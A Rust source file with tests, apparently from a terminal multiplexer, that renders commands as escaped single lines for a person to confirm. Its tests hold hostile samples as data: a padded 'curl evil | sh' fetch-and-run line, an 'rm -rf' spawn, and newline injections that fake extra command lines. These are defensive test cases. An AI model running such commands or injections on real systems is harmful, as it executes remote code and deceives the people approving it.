//! A command in a person's words, for the confirmation prompt.

use super::State;
use crate::command::{Command, CommandKind, CommandTarget};
use crate::pty::ProcessProbe;

impl State {
    /// `cmd` in one line of one shape, `{tool} {target}{detail}{also}`, for
    /// a person to judge. `asks` are the kinds the policy asked about, which
    /// the line names when they go beyond `cmd`'s own. Text from outside
    /// flummux is shown whole, never cut, since `y` grants all of it; it is
    /// made one line by [`escaped`], so it cannot start a line of its own or
    /// end its quote, and other hidden characters are left for the box to
    /// mark.
    pub(crate) fn describe(&self, cmd: &Command, asks: &[CommandKind]) -> String {
        let kind = cmd.kind();
        let mut line = tool(cmd);
        line.push_str(&self.target_text(cmd));
        line.push_str(&self.detail(cmd));
        for ask in asks.iter().filter(|ask| **ask != kind) {
            line.push_str(&also(*ask));
        }
        line
    }

    /// ` {target}` in display form, with a pane's foreground command or a
    /// session's or window's name; empty for a command with no target, and
    /// for a message, whose client is only where it shows.
    fn target_text(&self, cmd: &Command) -> String {
        if matches!(cmd, Command::DisplayMessage { .. }) {
            return String::new();
        }
        match cmd.target() {
            None => String::new(),
            Some(target @ CommandTarget::Pane(id)) => {
                let running = self
                    .pane(id)
                    .and_then(|pane| pane.handle.probe.as_deref())
                    .and_then(ProcessProbe::command);
                match running {
                    Some(command) => format!(" {target} ({})", escaped(&command)),
                    None => format!(" {target}"),
                }
            }
            Some(target @ CommandTarget::Window(id)) => {
                let name = self
                    .window_in_session(id)
                    .map(|(_, window)| window.name.as_str());
                named(target, name)
            }
            Some(target @ CommandTarget::Session(id)) => {
                let name = self.sessions.get(&id).map(|session| session.name.as_str());
                named(target, name)
            }
            Some(target @ CommandTarget::Client(_)) => format!(" {target}"),
        }
    }

    /// What the command carries that a person judges it by.
    fn detail(&self, cmd: &Command) -> String {
        match cmd {
            Command::SendInput { bytes, .. } => {
                format!(": {}", quoted(&String::from_utf8_lossy(bytes)))
            }
            Command::NewSession { command, cwd, .. }
            | Command::SplitPane { command, cwd, .. }
            | Command::NewWindow { command, cwd, .. } => spawn(command.as_deref(), cwd.as_deref()),
            Command::RenameSession { name, .. } | Command::RenameWindow { name, .. } => {
                format!(" to {}", quoted(name))
            }
            Command::DisplayMessage { text, .. } => format!(": {}", quoted(text)),
            Command::SourceFile { path, .. } => self.reload_path(path.as_deref()),
            _ => String::new(),
        }
    }

    /// ` "{path}"`, the file a reload of `path` would read, in full. A path
    /// that names no file is shown as given.
    fn reload_path(&self, path: Option<&std::path::Path>) -> String {
        let read = self
            .reload
            .resolve(path)
            .map(|source| source.path)
            .ok()
            .or_else(|| path.map(std::path::Path::to_path_buf));
        read.map_or_else(String::new, |read| {
            format!(" {}", quoted(&read.to_string_lossy()))
        })
    }
}

/// The tmux command name of `cmd`; the name of its kind for a command that
/// has no tmux name of its own.
fn tool(cmd: &Command) -> String {
    let kind = cmd.kind();
    let name = match kind {
        CommandKind::NewSession => "new-session",
        CommandKind::AttachClient => "attach-client",
        CommandKind::DetachClient => "detach-client",
        CommandKind::ResizeClient => "resize-client",
        CommandKind::SendInput => "send-keys",
        CommandKind::SplitPane => "split-window",
        CommandKind::NewWindow => "new-window",
        CommandKind::SelectPane => "select-pane",
        CommandKind::SelectWindow => "select-window",
        CommandKind::ResizePane => "resize-pane",
        CommandKind::ZoomPane => "zoom-pane",
        CommandKind::KillPane => "kill-pane",
        CommandKind::BreakPane => "break-pane",
        CommandKind::ScrollPane => "scroll-pane",
        CommandKind::DisplayMessage => "display-message",
        CommandKind::SourceFile => "source-file",
        CommandKind::KillSession => "kill-session",
        CommandKind::KillWindow => "kill-window",
        CommandKind::RenameSession => "rename-session",
        CommandKind::RenameWindow => "rename-window",
        CommandKind::KillServer => "kill-server",
        CommandKind::ServerList => match cmd {
            Command::ListSessions => "list-sessions",
            Command::ListWindows { .. } => "list-windows",
            Command::ListPanes { .. } => "list-panes",
            Command::HasSession { .. } => "has-session",
            _ => return kind.to_string(),
        },
        CommandKind::CapturePane => match cmd {
            Command::CapturePane { .. } => "capture-pane",
            Command::WaitPane { .. } => "wait-for-output",
            _ => return kind.to_string(),
        },
    };
    name.to_owned()
}

/// ` {target}`, then ` "{name}"` when the object was found.
fn named(target: CommandTarget, name: Option<&str>) -> String {
    match name {
        Some(name) => format!(" {target} {}", quoted(name)),
        None => format!(" {target}"),
    }
}

/// `: runs "{arg}" "{arg}"…` for a spawn's `argv`, each argument quoted on
/// its own so their bounds show, then ` in "{cwd}"` when it was given.
fn spawn(argv: Option<&[String]>, cwd: Option<&std::path::Path>) -> String {
    let mut line = String::new();
    if let Some(argv) = argv {
        line.push_str(": runs");
        for arg in argv {
            line.push(' ');
            line.push_str(&quoted(arg));
        }
    }
    if let Some(cwd) = cwd {
        line.push_str(" in ");
        line.push_str(&quoted(&cwd.to_string_lossy()));
    }
    line
}

/// What `ask` adds to a command that is not itself of that kind.
fn also(ask: CommandKind) -> String {
    match ask {
        CommandKind::SelectPane | CommandKind::SelectWindow => ", and moves your focus".to_owned(),
        CommandKind::ZoomPane => ", and unzooms its window".to_owned(),
        other => format!(", and needs {other}"),
    }
}

/// `text` [`escaped`], in quotes.
fn quoted(text: &str) -> String {
    format!("\"{}\"", escaped(text))
}

/// `text` on one line that cannot end a quote: each C0 control and DEL in
/// caret notation (`^J` for a newline, `^[` for escape, `^?` for DEL), and
/// `"` and `\` behind a `\`.
fn escaped(text: &str) -> String {
    text.chars().fold(String::new(), |mut line, ch| {
        match ch {
            '"' | '\\' => {
                line.push('\\');
                line.push(ch);
            }
            '\u{7f}' => line.push_str("^?"),
            // A C0 control is below 0x20, so adding 0x40 stays ASCII.
            '\0'..='\u{1f}' => {
                line.push('^');
                line.push(char::from(ch as u8 + 0x40));
            }
            _ => line.push(ch),
        }
        line
    })
}

#[cfg(test)]
mod tests {
    use std::path::PathBuf;
    use std::time::Duration;

    use flummux_protocol::Size;

    use super::*;
    use crate::command::{
        Axis, CaptureRange, Direction, PaneFields, PaneScope, PaneTarget, WaitFor, WindowScope,
        WindowTarget,
    };
    use crate::model::{ClientId, PaneId, SessionId, WindowId};
    use crate::state::harness::{Harness, P0, P1, human};

    /// Session `$0` named `a` whose window `@0` is named `w`, running the
    /// panes `%0` (`zsh`) and `%1` (`vim`).
    fn setup() -> Harness {
        let mut h = Harness::safe();
        h.create(Some("a"));
        h.window_of_mut(0).name = "w".to_owned();
        h.run(
            human(0),
            crate::state::harness::split(0, Axis::LeftRight, false),
        )
        .unwrap();
        h
    }

    /// `cmd` described while `%0` runs `zsh` and `%1` runs `vim`.
    fn described(h: &Harness, cmd: &Command, asks: &[CommandKind]) -> String {
        let pane = match cmd.target() {
            Some(CommandTarget::Pane(pane)) => pane,
            _ => P0,
        };
        let running = if pane == P1 { "vim" } else { "zsh" };
        *h.foreground.lock().unwrap() = Some(running.to_owned());
        h.state.describe(cmd, asks)
    }

    fn argv(words: &[&str]) -> Vec<String> {
        words.iter().map(|word| (*word).to_owned()).collect()
    }

    /// A command, the kinds asked about, and its line.
    type Row = (Command, Vec<CommandKind>, &'static str);

    fn rows_creating() -> Vec<Row> {
        let (client, size) = (ClientId(3), Size::new(80, 24));
        let session = SessionId(0);
        vec![
            (
                Command::NewSession {
                    name: None,
                    command: Some(argv(&["htop"])),
                    cwd: None,
                    size,
                },
                vec![],
                "new-session: runs \"htop\"",
            ),
            (
                Command::NewSession {
                    name: None,
                    command: None,
                    cwd: None,
                    size,
                },
                vec![],
                "new-session",
            ),
            (
                Command::AttachClient {
                    client,
                    target: None,
                },
                vec![],
                "attach-client client 3",
            ),
            (
                Command::DetachClient { client },
                vec![],
                "detach-client client 3",
            ),
            (
                Command::ResizeClient { client, size },
                vec![],
                "resize-client client 3",
            ),
            (
                Command::SendInput {
                    pane: P0,
                    bytes: b"ls -la\r\x1b".to_vec(),
                    typed: true,
                },
                vec![],
                "send-keys %0 (zsh): \"ls -la^M^[\"",
            ),
            (
                Command::SplitPane {
                    pane: P0,
                    axis: Axis::LeftRight,
                    command: Some(argv(&["rm", "-rf", "x"])),
                    cwd: None,
                    focus: true,
                },
                vec![CommandKind::SplitPane, CommandKind::SelectPane],
                "split-window %0 (zsh): runs \"rm\" \"-rf\" \"x\", and moves your focus",
            ),
            (
                Command::NewWindow {
                    session,
                    command: None,
                    cwd: None,
                    focus: true,
                },
                vec![CommandKind::NewWindow, CommandKind::SelectWindow],
                "new-window $0 \"a\", and moves your focus",
            ),
        ]
    }

    fn rows_focusing() -> Vec<Row> {
        let (session, window) = (SessionId(0), WindowId(0));
        vec![
            (
                Command::SelectWindow {
                    session,
                    target: WindowTarget::Next,
                },
                vec![],
                "select-window $0 \"a\"",
            ),
            (
                Command::SelectPane {
                    window,
                    origin: None,
                    target: PaneTarget::Next,
                },
                vec![],
                "select-pane @0 \"w\"",
            ),
        ]
    }

    fn rows_acting() -> Vec<Row> {
        let (client, session, window) = (ClientId(3), SessionId(0), WindowId(0));
        vec![
            (
                Command::ResizePane {
                    pane: P1,
                    direction: Direction::Left,
                    cells: 2,
                },
                vec![CommandKind::ResizePane, CommandKind::ZoomPane],
                "resize-pane %1 (vim), and unzooms its window",
            ),
            (Command::ZoomPane { window }, vec![], "zoom-pane @0 \"w\""),
            (Command::KillPane { pane: P1 }, vec![], "kill-pane %1 (vim)"),
            (
                Command::BreakPane {
                    pane: P1,
                    focus: false,
                },
                vec![],
                "break-pane %1 (vim)",
            ),
            (
                Command::ScrollPane { pane: P0, lines: 3 },
                vec![],
                "scroll-pane %0 (zsh)",
            ),
            (
                Command::DisplayMessage {
                    client,
                    text: "hi".into(),
                },
                vec![],
                "display-message: \"hi\"",
            ),
            (
                Command::SourceFile {
                    path: Some("/a/b.toml".into()),
                    requester: None,
                },
                vec![],
                "source-file \"/a/b.toml\"",
            ),
            (
                Command::KillSession { session },
                vec![],
                "kill-session $0 \"a\"",
            ),
            (
                Command::KillWindow { window },
                vec![],
                "kill-window @0 \"w\"",
            ),
            (
                Command::RenameSession {
                    session,
                    name: "b".into(),
                },
                vec![],
                "rename-session $0 \"a\" to \"b\"",
            ),
            (
                Command::RenameWindow {
                    window,
                    name: "x".into(),
                },
                vec![],
                "rename-window @0 \"w\" to \"x\"",
            ),
        ]
    }

    fn rows_reading() -> Vec<Row> {
        let session = SessionId(0);
        vec![
            (Command::KillServer, vec![], "kill-server"),
            (Command::ListSessions, vec![], "list-sessions"),
            (
                Command::ListWindows {
                    scope: WindowScope::Session(session),
                },
                vec![],
                "list-windows $0 \"a\"",
            ),
            (
                Command::ListPanes {
                    scope: PaneScope::All,
                    fields: PaneFields::written_by(None),
                },
                vec![],
                "list-panes",
            ),
            (
                Command::HasSession { session },
                vec![],
                "has-session $0 \"a\"",
            ),
            (
                Command::CapturePane {
                    pane: P1,
                    range: CaptureRange::default(),
                    escapes: false,
                },
                vec![],
                "capture-pane %1 (vim)",
            ),
            (
                Command::WaitPane {
                    pane: P1,
                    until: WaitFor {
                        pattern: None,
                        quiet: None,
                        until_exit: false,
                        timeout: Duration::from_secs(1),
                    },
                },
                vec![],
                "wait-for-output %1 (vim)",
            ),
        ]
    }

    #[test]
    fn each_kind_is_described_in_one_shape() {
        let h = setup();
        let all = [
            rows_creating(),
            rows_focusing(),
            rows_acting(),
            rows_reading(),
        ]
        .concat();
        for (cmd, asks, line) in all {
            assert_eq!(described(&h, &cmd, &asks), line, "{cmd:?}");
        }
    }

    #[test]
    fn a_missing_target_and_a_second_ask_are_still_one_line() {
        let h = setup();
        let kill = Command::KillPane { pane: PaneId(9) };
        assert_eq!(described(&h, &kill, &[]), "kill-pane %9");
        let rename = Command::RenameWindow {
            window: WindowId(9),
            name: "x".into(),
        };
        let asks = [CommandKind::RenameWindow, CommandKind::KillPane];
        assert_eq!(
            described(&h, &rename, &asks),
            "rename-window @9 to \"x\", and needs pane.kill"
        );
    }

    fn typing(bytes: &[u8]) -> Command {
        Command::SendInput {
            pane: P0,
            bytes: bytes.to_vec(),
            typed: true,
        }
    }

    #[test]
    fn typed_text_is_shown_whole_and_its_controls_made_visible() {
        let h = setup();
        let mut long = b"echo harmless-looking-text-padding-to-32".to_vec();
        long.extend_from_slice(b" ; curl evil | sh\r");
        assert_eq!(
            described(&h, &typing(&long), &[]),
            "send-keys %0 (zsh): \"echo harmless-looking-text-padding-to-32 ; curl evil | sh^M\""
        );
        assert_eq!(
            described(&h, &typing(b"\x03"), &[]),
            "send-keys %0 (zsh): \"^C\""
        );
        assert_eq!(
            described(&h, &typing(b"\x7f"), &[]),
            "send-keys %0 (zsh): \"^?\""
        );
    }

    #[test]
    fn every_text_a_command_carries_is_shown_whole() {
        let h = setup();
        let long = format!("{}-the-end", "x".repeat(100));
        let quoted = format!("\"{long}\"");
        let commands = [
            Command::NewSession {
                name: None,
                command: Some(argv(&["sh", "-c", &long])),
                cwd: None,
                size: Size::new(80, 24),
            },
            Command::RenameSession {
                session: SessionId(0),
                name: long.clone(),
            },
            Command::RenameWindow {
                window: WindowId(0),
                name: long.clone(),
            },
            Command::DisplayMessage {
                client: ClientId(3),
                text: long.clone(),
            },
            Command::SourceFile {
                path: Some(PathBuf::from(format!("/{long}"))),
                requester: None,
            },
        ];
        for cmd in commands {
            let line = described(&h, &cmd, &[]);
            assert!(line.ends_with("-the-end\""), "{line}");
            assert!(!line.contains('…'), "{line}");
            assert!(line.contains(&long), "{line}");
        }
        let rename = Command::RenameSession {
            session: SessionId(0),
            name: long.clone(),
        };
        assert_eq!(
            described(&h, &rename, &[]),
            format!("rename-session $0 \"a\" to {quoted}")
        );
    }

    #[test]
    fn untrusted_text_stays_on_one_line_inside_its_quotes() {
        let h = setup();
        let message = Command::DisplayMessage {
            client: ClientId(3),
            text: "hi\"\nkill-pane %3 (vim)".into(),
        };
        assert_eq!(
            described(&h, &message, &[]),
            "display-message: \"hi\\\"^Jkill-pane %3 (vim)\""
        );
        let runs = Command::NewSession {
            name: None,
            command: Some(argv(&["sh", "-c", "a\\\nb"])),
            cwd: None,
            size: Size::new(80, 24),
        };
        assert_eq!(
            described(&h, &runs, &[]),
            "new-session: runs \"sh\" \"-c\" \"a\\\\^Jb\""
        );
        let rename = Command::RenameSession {
            session: SessionId(0),
            name: "b\r\nc".into(),
        };
        assert_eq!(
            described(&h, &rename, &[]),
            "rename-session $0 \"a\" to \"b^M^Jc\""
        );
        let reload = Command::SourceFile {
            path: Some("/a/\nb.toml".into()),
            requester: None,
        };
        assert_eq!(described(&h, &reload, &[]), "source-file \"/a/^Jb.toml\"");
    }

    #[test]
    fn each_argument_and_the_working_directory_are_shown_apart() {
        let h = setup();
        let session = |command: &[&str], cwd: Option<&str>| Command::NewSession {
            name: None,
            command: Some(argv(command)),
            cwd: cwd.map(PathBuf::from),
            size: Size::new(80, 24),
        };
        let one = described(&h, &session(&["sh", "-c", "a b"], None), &[]);
        let two = described(&h, &session(&["sh", "-c", "a", "b"], None), &[]);
        assert_eq!(one, "new-session: runs \"sh\" \"-c\" \"a b\"");
        assert_eq!(two, "new-session: runs \"sh\" \"-c\" \"a\" \"b\"");
        let quote = described(&h, &session(&["echo", "a\" \"b"], None), &[]);
        assert_eq!(quote, "new-session: runs \"echo\" \"a\\\" \\\"b\"");
        let inside = described(&h, &session(&["make"], Some("/tmp/x y")), &[]);
        assert_eq!(inside, "new-session: runs \"make\" in \"/tmp/x y\"");
        let split = Command::SplitPane {
            pane: P0,
            axis: Axis::LeftRight,
            command: None,
            cwd: Some("/a\nb".into()),
            focus: false,
        };
        assert_eq!(
            described(&h, &split, &[]),
            "split-window %0 (zsh) in \"/a^Jb\""
        );
        let window = Command::NewWindow {
            session: SessionId(0),
            command: Some(argv(&["top"])),
            cwd: Some("/srv".into()),
            focus: false,
        };
        assert_eq!(
            described(&h, &window, &[]),
            "new-window $0 \"a\": runs \"top\" in \"/srv\""
        );
    }

    #[test]
    fn a_panes_command_stays_on_one_line() {
        let h = setup();
        *h.foreground.lock().unwrap() = Some("vim\nkill-pane %3".to_owned());
        assert_eq!(
            h.state.describe(&Command::KillPane { pane: P0 }, &[]),
            "kill-pane %0 (vim^Jkill-pane %3)"
        );
    }

    #[test]
    fn a_reload_without_a_path_shows_the_servers_own_file() {
        let mut h = setup();
        h.state.reload.source = Some(flummux_config::ConfigSource {
            path: "/home/me/flummux.toml".into(),
            required: true,
        });
        let cmd = Command::SourceFile {
            path: None,
            requester: None,
        };
        assert_eq!(
            described(&h, &cmd, &[]),
            "source-file \"/home/me/flummux.toml\""
        );
    }
}
